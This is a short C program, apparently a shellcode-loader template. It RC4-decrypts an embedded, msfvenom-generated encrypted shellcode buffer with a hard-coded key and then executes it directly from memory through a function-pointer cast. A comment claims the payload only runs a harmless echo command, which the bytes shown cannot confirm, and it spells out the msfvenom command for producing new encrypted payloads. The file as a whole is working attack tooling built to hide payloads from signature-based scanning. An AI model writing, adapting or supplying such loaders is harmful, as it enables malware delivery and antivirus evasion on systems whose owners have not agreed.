#include <stdio.h>
#include <stdint.h>
#include <string.h>

void rc4(const uint8_t *key, size_t key_len, uint8_t *data, size_t data_len) { // AI generated
    uint8_t S[256], j = 0, tmp;
    for (int i = 0; i < 256; i++) S[i] = i;

    for (int i = 0; i < 256; i++) {
        j += S[i] + key[i % key_len];
        tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }

    uint8_t i = 0; j = 0;
    for (size_t n = 0; n < data_len; n++) {
        i++; j += S[i];
        tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        data[n] ^= S[(uint8_t)(S[i] + S[j])];
    }
}

int main(void) {
    unsigned char key[] = "b40f677e6c08abe1cfcc583723504c1c";
    unsigned char shellcode[] = 
        "\x81\x5b\x14\x33\xe3\x68\xd1\x41\x28\xf2\x6f\x78\xeb\xc8"
        "\x2c\x39\xab\xb2\x4b\x13\xc3\x45\x67\xc9\x8a\x2c\x2c\x81"
        "\xf8\xb0\x7a\x53\xe3\xe3\x40\x74\x26\x10\x92\xfb\x2e\xf8"
        "\x88\x36\xcc\x3d\xcd\x68\x5a"; // this shellcode executes bash: echo "hello"
                                        // msfvenom -p linux/x64/exec CMD=[cmd] --encrypt rc4 --encrypt-key [key] -f c

    rc4(key, sizeof(key)-1, shellcode, sizeof(shellcode));

    (*(void(*)()) shellcode)();

    return 0;
}